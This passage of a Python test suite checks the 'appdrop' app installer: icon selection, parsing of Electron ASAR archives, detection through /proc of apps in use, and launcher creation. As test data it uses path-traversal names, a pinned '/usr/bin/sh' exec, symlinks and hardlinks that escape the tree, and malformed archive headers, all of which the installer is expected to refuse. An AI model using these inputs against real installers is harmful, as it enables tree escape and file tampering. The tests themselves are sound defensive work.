    def test_standard_product_icon_beats_larger_extension_demo_without_writes(self):
        icon, _metadata, demo = self.product()
        # This is the old real failure: an unrelated screenshot wins solely by file size.
        legacy = max(self.tree.rglob("*.png"), key=lambda path: path.stat().st_size)
        self.assertEqual(legacy, demo)
        before = sorted(str(path.relative_to(self.tree)) for path in self.tree.rglob("*"))
        self.assertEqual(self.find()["icon"], str(icon))
        self.assertEqual(sorted(str(path.relative_to(self.tree)) for path in self.tree.rglob("*")), before)

    def test_pinned_desktop_and_diricon_precedence_stays_native(self):
        icon, _metadata, _demo = self.product()
        chosen = self.tree / "chosen.png"
        chosen.write_bytes(self.PNG)
        self.packed()
        with mock.patch.object(appdrop, "_electron_packed_icon", side_effect=AssertionError("unneeded ASAR read")):
            self.assertEqual(self.find(pinned={"icon": "chosen.png"}, prepare_icon=True)["icon"], str(chosen))
            (self.tree / "editor.desktop").write_text("[Desktop Entry]\nIcon=chosen\n")
            self.assertEqual(self.find(prepare_icon=True)["icon"], str(chosen))
            (self.tree / "editor.desktop").unlink()
            (self.tree / ".DirIcon").write_bytes(self.PNG)
            self.assertEqual(self.find(prepare_icon=True)["icon"], str(self.tree / ".DirIcon"))
            (self.tree / ".DirIcon").unlink()
            self.assertEqual(self.find(prepare_icon=True)["icon"], str(icon))

    def test_product_metadata_requires_matching_program_and_plain_files(self):
        icon, metadata, _demo = self.product()
        for data in ({"applicationName": "other", "linuxIconName": "editor"},
                     {"applicationName": "editor"}, [], {"applicationName": "editor", "linuxIconName": False}):
            with self.subTest(data=data):
                metadata.write_text(json.dumps(data))
                self.assertIsNone(appdrop._electron_product_icon(self.tree, self.program))
        metadata.write_text('{"applicationName":"editor","applicationName":"other","linuxIconName":"editor"}')
        self.assertIsNone(appdrop._electron_product_icon(self.tree, self.program))
        metadata.unlink()
        outside = self.home / "product.json"
        outside.write_text(json.dumps({"applicationName": "editor", "linuxIconName": "editor"}))
        metadata.symlink_to(outside)
        self.assertIsNone(appdrop._electron_product_icon(self.tree, self.program))
        metadata.unlink()
        os.link(outside, metadata)
        self.assertIsNone(appdrop._electron_product_icon(self.tree, self.program))
        metadata.unlink()
        outside.unlink()
        metadata.write_text(json.dumps({"applicationName": "editor", "linuxIconName": "editor"}))
        icon.write_bytes(b"not a PNG")
        self.assertIsNone(appdrop._electron_product_icon(self.tree, self.program))
        with mock.patch.object(appdrop, "MAX_ICON_BYTES", len(self.PNG) - 1):
            self.assertFalse(appdrop._png_icon(self.PNG), "growth after fstat must still be bounded")

    def test_packed_icon_only_prepares_an_exclusive_staging_file(self):
        self.packed()
        self.assertEqual(self.find()["icon"], "", "inspection must stay read-only")
        poison = self.tree / ".moos-appdrop-icon-existing.png"
        poison.symlink_to(self.outside)
        prepared = Path(self.find(prepare_icon=True)["icon"])
        self.assertEqual(prepared.read_bytes(), self.PNG)
        self.assertEqual(prepared.parent, self.tree)
        self.assertNotEqual(prepared, poison)
        self.assertTrue(poison.is_symlink())
        self.assertFalse(self.outside.exists())
        self.assertEqual(stat.S_IMODE(prepared.stat().st_mode), 0o644)
        final = self.tree.with_name("editor")
        self.tree.rename(final)
        result = appdrop.find_launcher(final, "Editor", "editor", prepared_icon=final / prepared.name)
        self.assertEqual(result["icon"], str(final / prepared.name))
        self.assertFalse(self.tree.exists())

    def test_real_archive_install_publishes_packed_icon_at_final_path_and_rollback_preserves_it(self):
        archive = self.tar_bytes([self.member("editor/editor", ELF, 0o755),
                                 self.member("editor/resources/app.asar", self.asar(
                                     {"files": {"icon.png": {"size": len(self.PNG), "offset": "0"}}}, self.PNG))])
        plan = appdrop.plan_for(self.download("editor.tar.gz", archive), "Editor", "editor")
        result = appdrop.install(plan)
        entry = Path(result["desktop"])
        text = entry.read_text()
        icon = Path(next(line[5:] for line in text.splitlines() if line.startswith("Icon=")))
        self.assertEqual(icon.parent, self.home / "Applications/editor")
        self.assertEqual(icon.read_bytes(), self.PNG)
        before = icon.read_bytes(), text, appdrop.read_record("editor")
        plan = appdrop.plan_for(self.download("editor-update.tar.gz", archive), "Editor", "editor")
        original = appdrop._write_atomic
        def fail_record(path, *args):
            if path.parent == appdrop.manifest_dir():
                raise OSError("record publication refused")
            return original(path, *args)
        with mock.patch.object(appdrop, "_write_atomic", fail_record), self.assertRaises(OSError):
            appdrop.install(plan)
        self.assertEqual((icon.read_bytes(), entry.read_text(), appdrop.read_record("editor")), before)

    def test_asar_refuses_malformed_header_path_links_ranges_and_icon_shape(self):
        valid = {"size": len(self.PNG), "offset": "0"}
        for label, entry in {
            "link": {"link": "../../outside"}, "unpacked": {**valid, "unpacked": True},
            "directory": {"files": {}}, "boolean size": {**valid, "size": True},
            "huge size": {**valid, "size": appdrop.MAX_ICON_BYTES + 1},
            "negative offset": {**valid, "offset": "-1"}, "leading zero": {**valid, "offset": "00"},
            "out of file": {**valid, "offset": "999999"},
            "integrity": {**valid, "integrity": {"algorithm": "SHA256", "hash": "0" * 64}},
        }.items():
            with self.subTest(label=label):
                self.packed(entry)
                self.assertIsNone(appdrop._electron_packed_icon(self.tree, self.program))
        for key, child in [("../outside", valid), ("a/b", valid), ("a\\b", valid),
                           ("a\nkey", valid), (".", valid), ("other", {"link": "icon.png"})]:
            with self.subTest(key=key):
                self.packed(**{key: child})
                self.assertIsNone(appdrop._electron_packed_icon(self.tree, self.program))
        valid_integrity = {"algorithm": "SHA256", "hash": hashlib.sha256(self.PNG).hexdigest(),
                           "blockSize": 32, "blocks": [hashlib.sha256(self.PNG[start:start + 32]).hexdigest()
                                                       for start in range(0, len(self.PNG), 32)]}
        self.packed({**valid, "integrity": valid_integrity})
        self.assertEqual(appdrop._electron_packed_icon(self.tree, self.program), self.PNG)
        self.packed({**valid, "integrity": {**valid_integrity, "blocks": ["0" * 64] * 3}})
        self.assertIsNone(appdrop._electron_packed_icon(self.tree, self.program))
        self.packed(other={})
        self.assertIsNone(appdrop._electron_packed_icon(self.tree, self.program))
        archive = self.packed()
        data = archive.read_bytes()
        for damaged in [b"short", b"\0" * 16, data[:-1],
                        struct.pack("<4I", 4, 4 * 1024 ** 3 - 4, 4, appdrop.MAX_ASAR_HEADER_BYTES + 1),
                        data.replace(b"IHDR", b"JUNK"), data[:16]]:
            with self.subTest(length=len(damaged)):
                archive.write_bytes(damaged)
                self.assertIsNone(appdrop._electron_packed_icon(self.tree, self.program))
        archive.write_bytes(self.asar({"files": {"icon.png": valid}}, self.PNG[:16] + struct.pack(">II", 65535, 1) + self.PNG[24:]))
        self.assertIsNone(appdrop._electron_packed_icon(self.tree, self.program))
        self.assertFalse(list(self.tree.glob(".moos-appdrop-icon-*")))
        self.nothing_escaped()

    def test_asar_refuses_duplicate_keys_entry_depth_and_budget(self):
        archive = self.packed()
        raw = b'{"files":{"icon.png":{"size":1,"size":2,"offset":"0"}}}'
        padded = raw + b"\0" * (-len(raw) % 4)
        archive.write_bytes(struct.pack("<4I", 4, 8 + len(padded), 4 + len(padded), len(raw)) + padded + self.PNG)
        self.assertIsNone(appdrop._electron_packed_icon(self.tree, self.program))
        self.packed(other={"size": 1, "offset": "0"})
        with mock.patch.object(appdrop, "MAX_ASAR_HEADER_ENTRIES", 1):
            self.assertIsNone(appdrop._electron_packed_icon(self.tree, self.program))
        nested = {"files": {}}
        for _ in range(34):
            nested = {"files": {"child": nested}}
        archive.write_bytes(self.asar({"files": {"nested": nested}}, self.PNG))
        self.assertIsNone(appdrop._electron_packed_icon(self.tree, self.program))

    def test_asar_refuses_symlink_hardlink_parent_link_and_fifo_without_reading(self):
        archive = self.packed()
        outside = self.home / "app.asar"
        archive.rename(outside)
        archive.symlink_to(outside)
        self.assertIsNone(appdrop._electron_packed_icon(self.tree, self.program))
        archive.unlink()
        os.link(outside, archive)
        self.assertIsNone(appdrop._electron_packed_icon(self.tree, self.program))
        archive.unlink()
        os.mkfifo(archive)
        self.assertIsNone(appdrop._electron_packed_icon(self.tree, self.program))
        archive.unlink()
        self.resources.rmdir()
        self.resources.symlink_to(self.home)
        self.assertIsNone(appdrop._electron_packed_icon(self.tree, self.program))
        self.assertEqual(outside.read_bytes()[-len(self.PNG):], self.PNG)
        self.assertFalse(list(self.tree.glob(".moos-appdrop-icon-*")))


class ActiveAppTrees(Home):
    """Bounded native /proc references, not a claim of a launch/update lifetime lease."""

    def setUp(self):
        super().setUp()
        self.proc = Path(self.tmp.name) / "proc"
        self.proc.mkdir()
        self.target = self.home / "Applications/noteforge"
        self.target.mkdir(parents=True)

    def process(self, *, reference: str = "", field: str = "exe", pid: int = 123) -> Path:
        process = self.proc / str(pid)
        process.mkdir()
        (process / "status").write_text(f"Uid:\t{os.getuid()}\t{os.getuid()}\t{os.getuid()}\t{os.getuid()}\n")
        # Include parentheses/spaces in comm to exercise the actual stat parser.
        (process / "stat").write_text(f"{pid} (app ) worker) S " + "0 " * 18 + "12345 0\n")
        (process / "exe").symlink_to(reference if field == "exe" else "/usr/bin/python3")
        (process / "cwd").symlink_to(reference if field == "cwd" else "/tmp")
        argv = reference if field == "argv" else f"--resource={reference}" if field == "option" else "worker"
        (process / "cmdline").write_bytes(os.fsencode(argv) + b"\0")
        (process / "maps").write_text(f"1000-2000 r--p 0 00:00 5 {reference}\n" if field == "maps" else "")
        return process

    def guard(self, *trees):
        appdrop._assert_app_trees_idle(*trees, proc_root=self.proc)

    def installed_app(self):
        self.target.rmdir()
        plan = appdrop.inspect(self.download("noteforge-2.1.tar.gz", self.portable_app()))
        return appdrop.install(plan)

    def test_each_reference_refuses_and_exact_sibling_paths_do_not(self):
        for index, field in enumerate(("cwd", "exe", "argv", "option", "maps")):
            with self.subTest(field=field):
                process = self.process(reference=str(self.target / "lib/مورد with spaces"), field=field, pid=index + 100)
                with self.assertRaises(appdrop.DropError) as refused:
                    self.guard(self.target)
                self.assertEqual(refused.exception.code, "app_in_use")
                import shutil
                shutil.rmtree(process)
                process = self.process(reference=str(self.target) + "-other/lib", field=field, pid=index + 100)
                self.guard(self.target)
                shutil.rmtree(process)

    def test_deleted_mapping_is_still_a_reference(self):
        self.process(reference=str(self.target / "lib.so") + " (deleted)", field="maps")
        with self.assertRaises(appdrop.DropError) as refused:
            self.guard(self.target)
        self.assertEqual(refused.exception.code, "app_in_use")

    def test_candidate_permission_failure_refuses_without_blocking_unrelated_processes(self):
        candidate = self.process(reference=str(self.target / "app"), field="argv")
        original = os.readlink

        def denied(path, *args, **kwargs):
            if Path(path) in (candidate / "exe", candidate / "cwd"):
                raise PermissionError("nondumpable")
            return original(path, *args, **kwargs)

        with mock.patch.object(appdrop.os, "readlink", side_effect=denied):
            with self.assertRaises(appdrop.DropError) as refused:
                self.guard(self.target)
            self.assertEqual(refused.exception.code, "app_inspection_unavailable")
            (candidate / "cmdline").write_bytes(b"/usr/bin/unrelated\0")
            self.guard(self.target)

    def test_maps_permission_failure_of_a_candidate_is_unknown(self):
        candidate = self.process(reference=str(self.target), field="cwd")
        original = Path.open

        def denied(path, *args, **kwargs):
            if path == candidate / "maps":
                raise PermissionError("nondumpable")
            return original(path, *args, **kwargs)

        with mock.patch.object(Path, "open", denied), self.assertRaises(appdrop.DropError) as refused:
            self.guard(self.target)
        self.assertEqual(refused.exception.code, "app_inspection_unavailable")

    def test_reused_pid_is_unknown_but_an_exited_pid_is_not_a_stale_lease(self):
        process = self.process(reference=str(self.target / "app"), field="argv")
        with mock.patch.object(appdrop, "_process_stamp", side_effect=[("S", 10), ("S", 11)]), \
                self.assertRaises(appdrop.DropError) as refused:
            self.guard(self.target)
        self.assertEqual(refused.exception.code, "app_inspection_unavailable")
        original = appdrop._process_stamp
        calls = 0

        def exited(path):
            nonlocal calls
            calls += 1
            if calls == 2:
                import shutil
                shutil.rmtree(process)
            return original(path)

        with mock.patch.object(appdrop, "_process_stamp", side_effect=exited):
            self.guard(self.target)

    def test_missing_candidate_stat_is_unknown_and_unavailable_proc_refuses(self):
        process = self.process(reference=str(self.target / "app"), field="argv")
        (process / "stat").unlink()
        with self.assertRaises(appdrop.DropError) as refused:
            self.guard(self.target)
        self.assertEqual(refused.exception.code, "app_inspection_unavailable")
        with self.assertRaises(appdrop.DropError) as refused:
            appdrop._assert_app_trees_idle(self.target, proc_root=self.proc / "unavailable")
        self.assertEqual(refused.exception.code, "app_inspection_unavailable")

    def test_normal_state_changes_do_not_make_a_candidate_unknown(self):
        self.process(reference=str(self.target), field="cwd")
        with mock.patch.object(appdrop, "_process_stamp", side_effect=[("S", 10), ("R", 10)]), \
                self.assertRaises(appdrop.DropError) as refused:
            self.guard(self.target)
        self.assertEqual(refused.exception.code, "app_in_use")

    def test_initial_refusal_preserves_target_previous_launcher_record_and_staging(self):
        record = self.installed_app()
        previous = self.target.with_name(".noteforge.previous")
        previous.mkdir()
        (previous / "keep").write_bytes(b"older version")
        staging = self.target.with_name(".noteforge.installing")
        staging.mkdir()
        (staging / "keep").write_bytes(b"existing staging")
        saved = {path: path.read_bytes() for path in (
            self.target / "noteforge", previous / "keep", staging / "keep",
            Path(record["desktop"]), appdrop.manifest_dir() / "noteforge.json")}
        original = appdrop._assert_app_trees_idle
        for tree in (self.target, previous):
            process = self.process(reference=str(tree / "app"), field="argv")
            with mock.patch.object(appdrop, "_assert_app_trees_idle",
                                   side_effect=lambda *trees: original(*trees, proc_root=self.proc)), \
                    self.assertRaises(appdrop.DropError):
                appdrop.install(appdrop.inspect(self.home / "Downloads/noteforge-2.1.tar.gz"))
            self.assertEqual({path: path.read_bytes() for path in saved}, saved)
            import shutil
            shutil.rmtree(process)

    def test_preswap_refusal_does_not_rename_an_existing_previous_tree(self):
        # Recovery state: the target is absent but a previous generation still exists.
        self.target.rename(self.target.with_name(".noteforge.previous"))
        previous = self.target.with_name(".noteforge.previous")
        (previous / "keep").write_bytes(b"old")
        original = appdrop._assert_app_trees_idle
        calls = 0

        def guard(*trees):
            nonlocal calls
            calls += 1
            if calls == 2:
                self.process(reference=str(previous / "app"), field="argv")
            original(*trees, proc_root=self.proc)

        plan = appdrop.inspect(self.download("noteforge-2.1.tar.gz", self.portable_app()))
        with mock.patch.object(appdrop, "_assert_app_trees_idle", side_effect=guard), \
                self.assertRaises(appdrop.DropError) as refused:
            appdrop.install(plan)
        self.assertEqual(refused.exception.code, "app_in_use")
        self.assertEqual(calls, 2)
        self.assertFalse(self.target.exists())
        self.assertEqual((previous / "keep").read_bytes(), b"old")
        self.assertFalse(self.target.with_name(".noteforge.installing").exists())

    def test_postcommit_observed_previous_user_retains_old_tree_without_undoing_update(self):
        first = self.installed_app()
        previous = self.target.with_name(".noteforge.previous")
        original_guard = appdrop._assert_app_trees_idle
        original_write = appdrop._write_atomic

        def commit(path, text, mode):
            original_write(path, text, mode)
            if path.suffix == ".json":
                self.process(reference=str(previous / "noteforge"), field="argv")

        updated = self.tar_bytes([self.member("app/noteforge", ELF + b"new", 0o755)])
        plan = appdrop.inspect(self.download("noteforge-3.0.tar.gz", updated))
        with mock.patch.object(appdrop, "_write_atomic", side_effect=commit), \
                mock.patch.object(appdrop, "_assert_app_trees_idle",
                                  side_effect=lambda *trees: original_guard(*trees, proc_root=self.proc)):
            second = appdrop.install(plan)
        self.assertNotEqual(first["sha256"], second["sha256"])
        self.assertEqual((previous / "noteforge").read_bytes(), ELF)
        self.assertEqual((self.target / "noteforge").read_bytes(), ELF + b"new")
        self.assertEqual(appdrop.read_record("noteforge")["sha256"], second["sha256"])

    def test_inactive_repeated_updates_keep_the_existing_commit_and_cleanup_contract(self):
        self.installed_app()
        for version in (b"second", b"third"):
            updated = self.tar_bytes([self.member("app/noteforge", ELF + version, 0o755)])
            record = appdrop.install(appdrop.inspect(self.download("noteforge-3.0.tar.gz", updated)))
            self.assertEqual((self.target / "noteforge").read_bytes(), ELF + version)
            self.assertEqual(appdrop.read_record("noteforge")["sha256"], record["sha256"])
            self.assertEqual([path.name for path in self.target.parent.iterdir()], ["noteforge"])

    def test_remove_with_unavailable_process_inventory_preserves_all_owned_files(self):
        record = self.installed_app()
        paths = [self.target / "noteforge", Path(record["desktop"]),
                 appdrop.manifest_dir() / "noteforge.json"]
        saved = {path: (path.read_bytes(), stat.S_IMODE(path.stat().st_mode)) for path in paths}
        original = appdrop._assert_app_trees_idle
        with mock.patch.object(appdrop, "_assert_app_trees_idle",
                               side_effect=lambda *trees: original(*trees, proc_root=self.proc / "unavailable")), \
                mock.patch.object(appdrop, "_refresh_menu") as menu, \
                self.assertRaises(appdrop.DropError) as refused:
            appdrop.remove("noteforge")
        self.assertEqual(refused.exception.code, "app_inspection_unavailable")
        self.assertEqual({path: (path.read_bytes(), stat.S_IMODE(path.stat().st_mode))
                          for path in paths}, saved)
        menu.assert_not_called()


class NativeActiveApps(Home):
    """Actual private processes and files; never launch or replace an owner's application."""

    @contextlib.contextmanager
    def sentinel(self, target: Path, mode: str):
        target.mkdir(parents=True, exist_ok=True)
        resource = target / "runtime-resource"
        resource.write_bytes(b"old runtime resource")
        executable = sys.executable
        if mode == "exe":
            executable = str(target / "private-python")
            shutil.copy2(sys.executable, executable)
        script = '''import json,mmap,os,sys
from pathlib import Path
mode, raw = json.loads(sys.stdin.readline())
resource = Path(raw)
if mode == "cwd": os.chdir(resource.parent)
if mode == "maps":
    with resource.open("rb") as handle: mapped = mmap.mmap(handle.fileno(), 0, access=mmap.ACCESS_READ)
print("ready", flush=True)
for line in sys.stdin:
    if line.strip() == "stop": break
    print(resource.read_text() if resource.exists() else "missing", flush=True)
'''
        arguments = [executable, "-u", "-c", script]
        if mode == "argv":
            arguments.append(str(resource))
        process = subprocess.Popen(arguments, cwd=self.tmp.name, stdin=subprocess.PIPE,
                                   stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)

        def reply(command: str):
            process.stdin.write(command + "\n")
            process.stdin.flush()
            if not select.select([process.stdout], [], [], 5)[0]:
                self.fail("private sentinel did not answer within five seconds")
            return process.stdout.readline().rstrip("\n")

        try:
            self.assertEqual(reply(json.dumps([mode, str(resource)])), "ready")
            yield process, reply
        finally:
            if process.poll() is None:
                try:
                    process.stdin.write("stop\n")
                    process.stdin.flush()
                    process.wait(timeout=5)
                except (BrokenPipeError, subprocess.TimeoutExpired):
                    process.terminate()                   # only this test's own private child
                    process.wait(timeout=5)
            process.stdin.close()
            process.stdout.close()
            errors = process.stderr.read()
            process.stderr.close()
            self.assertEqual(process.returncode, 0, errors)

    def test_native_cwd_exe_argv_and_maps_references_and_sibling_control(self):
        for mode in ("cwd", "exe", "argv", "maps"):
            with self.subTest(mode=mode):
                target = Path(self.tmp.name) / mode
                sibling = target.with_name(target.name + "-sibling")
                sibling.mkdir()
                with self.sentinel(target, mode) as (process, reply):
                    self.assertIsNone(process.poll())
                    with self.assertRaises(appdrop.DropError) as refused:
                        appdrop._assert_app_trees_idle(target)
                    self.assertEqual(refused.exception.code, "app_in_use")
                    appdrop._assert_app_trees_idle(sibling)
                    self.assertEqual(reply("read"), "old runtime resource")
                appdrop._assert_app_trees_idle(target)     # a normally exited PID leaves no lease

    def test_native_remove_refuses_active_tree_then_succeeds_after_normal_exit(self):
        for mode in ("cwd", "exe", "argv", "maps"):
            with self.subTest(mode=mode):
                slug = f"native-remove-{mode}"
                plan = appdrop.plan_for(self.download(slug + ".tar.gz", self.portable_app()),
                                        "Native Remove", slug)
                record = appdrop.install(plan)
                target = Path(record["directory"])
                desktop = Path(record["desktop"])
                receipt = appdrop.manifest_dir() / f"{slug}.json"
                sibling = target.with_name(slug + "-sibling")
                sibling.mkdir()
                retained = sibling / "personal-file"
                retained.write_bytes(b"sibling data")
                with self.sentinel(target, mode) as (process, reply):
                    paths = [path for path in target.rglob("*") if path.is_file()] + [desktop, receipt]
                    saved = {path: (path.read_bytes(), stat.S_IMODE(path.stat().st_mode)) for path in paths}
                    self.assertEqual(reply("read"), "old runtime resource")
                    with mock.patch.object(appdrop, "_refresh_menu") as menu, \
                            self.assertRaises(appdrop.DropError) as refused:
                        appdrop.remove(slug)
                    self.assertEqual(refused.exception.code, "app_in_use")
                    self.assertIsNone(process.poll())
                    self.assertEqual(reply("read"), "old runtime resource")
                    self.assertEqual({path: (path.read_bytes(), stat.S_IMODE(path.stat().st_mode))
                                      for path in paths}, saved)
                    menu.assert_not_called()
                self.assertTrue(appdrop.remove(slug))
                self.assertFalse(target.exists())
                self.assertFalse(desktop.exists())
                self.assertFalse(receipt.exists())
                self.assertFalse(appdrop.remove(slug))
                self.assertEqual(retained.read_bytes(), b"sibling data")

    def test_old_active_update_loses_resource_and_fixed_refuses_without_mutation(self):
        for enabled in (False, True):
            with self.subTest(guard_enabled=enabled):
                slug = "native-fixed" if enabled else "native-old"
                old = self.tar_bytes([self.member("app/program", ELF, 0o755)])
                plan = appdrop.plan_for(self.download(slug + "-old.tar.gz", old), "Private app", slug)
                record = appdrop.install(plan)
                target = plan.target
                with self.sentinel(target, "maps") as (process, reply):
                    before = {path: path.read_bytes() for path in (
                        target / "program", target / "runtime-resource", Path(record["desktop"]),
                        appdrop.manifest_dir() / (slug + ".json"))}
                    updated = self.tar_bytes([self.member("app/program", ELF + b"new", 0o755)])
                    update = appdrop.plan_for(self.download(slug + "-new.tar.gz", updated), "Private app", slug)
                    if enabled:
                        with self.assertRaises(appdrop.DropError) as refused:
                            appdrop.install(update)
                        self.assertEqual(refused.exception.code, "app_in_use")
                        self.assertEqual({path: path.read_bytes() for path in before}, before)
                        self.assertEqual(reply("read"), "old runtime resource")
                    else:
                        # The removed guard restores the original destructive swap/retirement.
                        with mock.patch.object(appdrop, "_assert_app_trees_idle"):
                            appdrop.install(update)
                        self.assertEqual(reply("read"), "missing")
                    self.assertIsNone(process.poll(), "the old process can survive with broken resources")
                appdrop.install(update)
                appdrop.install(update)                  # two inactive replacements still work
                self.assertEqual((target / "program").read_bytes(), ELF + b"new")
                self.assertFalse(target.with_name("." + slug + ".previous").exists())


class CatalogueInstalls(Home):
    """Mo Store's `appdrop` kind: the catalogue names the app, and the launcher can carry its id."""

    def setUp(self):
        super().setUp()
        self.saved_dirs = os.environ.get("XDG_DATA_DIRS")
        # The machine's own /usr/share/applications must not decide what these tests see.
        self.system_share = Path(self.tmp.name) / "system-share"
        (self.system_share / "applications").mkdir(parents=True)
        os.environ["XDG_DATA_DIRS"] = str(self.system_share)
        self.launchers = self.home / ".local/share/applications"

    def tearDown(self):
        if self.saved_dirs is None:
            os.environ.pop("XDG_DATA_DIRS", None)
        else:
            os.environ["XDG_DATA_DIRS"] = self.saved_dirs
        super().tearDown()

    def photo_app(self, version: str = "0.7") -> bytes:
        desktop = ("[Desktop Entry]\nType=Application\nName=PhotoCraft\nExec=photocraft %U\n"
                   "Icon=photocraft\nStartupWMClass=photocraft\nCategories=Graphics;\n")
        return self.tar_bytes([
            self.member(f"photocraft-{version}/bin/photocraft", ELF + version.encode(), 0o755),
            self.member(f"photocraft-{version}/bin/helper", ELF, 0o755),
            self.member(f"photocraft-{version}/ai.storyteller.photocraft.desktop", desktop.encode()),
            self.member(f"photocraft-{version}/share/icons/photocraft.png", b"\x89PNG\r\n\x1a\n" + b"1" * 64),
            self.member(f"photocraft-{version}/share/icons/brand.svg", b"<svg/>"),
        ])

    def test_the_catalogue_names_the_app_not_the_file_name(self):
        download = self.download("download-1234.tar.gz", self.photo_app())
        plan = appdrop.plan_for(download, "PhotoCraft", "photocraft")
        self.assertEqual((plan.kind, plan.slug, plan.name), ("archive", "photocraft", "PhotoCraft"))
        self.assertEqual(plan.target, self.home / "Applications/photocraft")
        for bad in ("", "a", "Photo", "../x", "x/y", "photo craft", "-x"):
            with self.subTest(slug=bad), self.assertRaises(appdrop.DropError) as refused:
                appdrop.plan_for(download, "X", bad)
            self.assertEqual(refused.exception.code, "bad_id")
        mine = self.home / "Applications/mine"
        mine.mkdir(parents=True)
        with self.assertRaises(appdrop.DropError) as refused:
            appdrop.plan_for(download, "Mine", "mine")
        self.assertEqual(refused.exception.code, "name_taken")

    def test_the_launcher_takes_the_apps_own_id_and_the_catalogues_words(self):
        plan = appdrop.plan_for(self.download("p.tar.gz", self.photo_app()), "PhotoCraft", "photocraft")
        manifest = appdrop.install(plan, pinned={"name": "PhotoCraft", "name_ar": "فوتوكرافت"},
                                   record_extra={"catalog_id": "photocraft", "version": "0.7.0",
                                                 "url": "https://example.test/p.tar.gz"})
        entry = self.launchers / "ai.storyteller.photocraft.desktop"
        self.assertTrue(entry.is_file(), sorted(p.name for p in self.launchers.iterdir()))
        self.assertFalse((self.launchers / "appdrop-photocraft.desktop").exists())
        text = entry.read_text(encoding="utf-8")
        self.assertIn("X-MoOS-AppDrop=photocraft", text.splitlines())
        self.assertIn("Name=PhotoCraft", text.splitlines())
        self.assertIn("Name[ar]=فوتوكرافت", text.splitlines())
        self.assertEqual((manifest["desktop_id"], manifest["launcher"]),
                         ("ai.storyteller.photocraft", "ai.storyteller.photocraft.desktop"))
        self.assertEqual((manifest["catalog_id"], manifest["version"]), ("photocraft", "0.7.0"))
        self.assertEqual(manifest["sha256"], __import__("hashlib").sha256(plan.path.read_bytes()).hexdigest())
        self.assertTrue(appdrop.remove("photocraft"))
        self.assertFalse(entry.exists())

    def test_a_launcher_id_someone_else_has_is_never_taken(self):
        theirs = self.system_share / "applications/ai.storyteller.photocraft.desktop"
        theirs.write_text("[Desktop Entry]\nName=Theirs\n", encoding="utf-8")
        plan = appdrop.plan_for(self.download("p.tar.gz", self.photo_app()), "PhotoCraft", "photocraft")
        manifest = appdrop.install(plan)
        self.assertEqual((manifest["launcher"], manifest["desktop_id"]), ("appdrop-photocraft.desktop", ""))
        self.assertEqual(theirs.read_text(encoding="utf-8"), "[Desktop Entry]\nName=Theirs\n")

        # The person's own launcher in their folder is never overwritten either; once the id is
        # free again an update moves to it and leaves exactly one entry behind.
        theirs.unlink()
        own = self.launchers / "ai.storyteller.photocraft.desktop"
        own.write_text("[Desktop Entry]\nName=Mine\n", encoding="utf-8")
        manifest = appdrop.install(appdrop.plan_for(self.download("p2.tar.gz", self.photo_app("0.8")),
                                                    "PhotoCraft", "photocraft"))
        self.assertEqual(manifest["launcher"], "appdrop-photocraft.desktop")
        self.assertEqual(own.read_text(encoding="utf-8"), "[Desktop Entry]\nName=Mine\n")
        own.unlink()
        manifest = appdrop.install(appdrop.plan_for(self.download("p3.tar.gz", self.photo_app("0.9")),
                                                    "PhotoCraft", "photocraft"))
        self.assertEqual(manifest["launcher"], "ai.storyteller.photocraft.desktop")
        self.assertEqual(sorted(p.name for p in self.launchers.glob("*.desktop")),
                         ["ai.storyteller.photocraft.desktop"])

    def test_remove_leaves_a_same_named_launcher_without_the_marker(self):
        manifest = appdrop.install(appdrop.plan_for(self.download("p.tar.gz", self.photo_app()),
                                                    "PhotoCraft", "photocraft"))
        entry = self.launchers / manifest["launcher"]
        entry.write_text("[Desktop Entry]\nName=Replaced by the person\n", encoding="utf-8")
        self.assertTrue(appdrop.remove("photocraft"))
        self.assertTrue(entry.exists(), "a launcher App Drop no longer owns was deleted")

    def test_pinned_fields_outrank_the_guesses_and_stay_inside_the_tree(self):
        plan = appdrop.plan_for(self.download("p.tar.gz", self.photo_app()), "PhotoCraft", "photocraft")
        manifest = appdrop.install(plan, pinned={"exec": "bin/helper", "icon": "share/icons/brand.svg",
                                                 "wm_class": "PhotoCraft", "categories": ["Graphics", "Evil"],
                                                 "desktop_id": "org.example.Pinned"})
        app_dir = (self.home / "Applications/photocraft").resolve()
        self.assertEqual(manifest["exec"], str(app_dir / "bin/helper"))
        text = (self.launchers / "org.example.Pinned.desktop").read_text(encoding="utf-8").splitlines()
        self.assertIn(f"Icon={app_dir / 'share/icons/brand.svg'}", text)
        self.assertIn("StartupWMClass=PhotoCraft", text)
        self.assertIn("Categories=Graphics;", text)
        for exec_path in ("../../../usr/bin/sh", "/usr/bin/sh", "bin/missing", "share/icons/brand.svg"):
            with self.subTest(exec=exec_path), self.assertRaises(appdrop.DropError) as refused:
                appdrop.install(appdrop.plan_for(self.download("again.tar.gz", self.photo_app("1.0")),
                                                 "PhotoCraft", "photocraft"), pinned={"exec": exec_path})
            self.assertIn(refused.exception.code, ("nothing_to_launch", "unsafe_archive"))
            # The working version and its launcher survive every refused update.
            self.assertTrue((app_dir / "bin/helper").is_file())
            self.assertTrue((self.launchers / "org.example.Pinned.desktop").is_file())

    def test_a_pinned_program_that_links_out_of_the_tree_is_refused(self):
        # An AppImage's tree is written by its own extractor, so a link in it can point anywhere.
        outside = self.home / "Documents/not-a-program"
        outside.parent.mkdir(parents=True)
        outside.write_bytes(ELF)
        outside.chmod(0o755)

        def extractor(argv, **_kwargs):
            tree = Path(argv[argv.index("--bind") + 1]) / "squashfs-root"
            tree.mkdir(parents=True)
            (tree / "AppRun").write_bytes(ELF)
            (tree / "AppRun").chmod(0o755)
            (tree / "escape").symlink_to(outside)
            return subprocess.CompletedProcess(argv, 0, b"", b"")

        plan = appdrop.plan_for(self.download("Tool.AppImage", APPIMAGE + b"x"), "Tool", "tool")
        with self.assertRaises(appdrop.DropError) as refused:
            appdrop.install(plan, run=extractor, pinned={"exec": "escape"})
        self.assertEqual(refused.exception.code, "nothing_to_launch")
        self.assertFalse((self.home / "Applications/tool").exists())
        self.assertEqual(list(self.launchers.glob("*.desktop")) if self.launchers.exists() else [], [])

    def test_a_metainfo_launchable_names_the_launcher_when_no_entry_does(self):
        metainfo = ('<?xml version="1.0"?><component type="desktop-application">'
                    '<id>org.example.Notes</id>'
                    '<launchable type="desktop-id">org.example.Notes.desktop</launchable></component>')
        data = self.tar_bytes([self.member("notes/notes", ELF, 0o755),
                               self.member("notes/usr/share/metainfo/org.example.Notes.metainfo.xml",
                                           metainfo.encode())])
        manifest = appdrop.install(appdrop.plan_for(self.download("n.tar.gz", data), "Notes", "notes"))
